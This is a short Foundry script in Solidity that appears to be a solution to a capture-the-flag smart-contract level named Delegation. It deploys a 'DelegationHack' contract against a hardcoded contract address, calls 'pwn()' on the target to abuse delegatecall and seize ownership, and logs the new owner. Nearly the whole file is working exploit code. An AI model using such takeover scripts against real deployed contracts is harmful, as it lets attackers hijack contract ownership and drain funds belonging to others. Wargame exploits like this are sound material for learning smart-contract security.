//SPDX-License-Tdentifier:MIT
pragma solidity ^0.8.20;

import {Script, console} from "forge-std/Script.sol";
import {DelegationHack} from "../src/DelegationHack.sol";

contract DeployDelegationHack is Script {
    function run() external {
        address target = 0x72aBfC200796274B30aAb2fB5B2F35e47fe063f1;
        vm.startBroadcast();
        DelegationHack hack = new DelegationHack(target);
        (bool success, ) = target.call(abi.encodeWithSignature("pwn()"));
        require(success, "pwn failed");
        vm.stopBroadcast();
        address newOwner = hack.newOwner();
        console.log("new owner: ", newOwner);
        console.log("caller address ", msg.sender);
    }
}
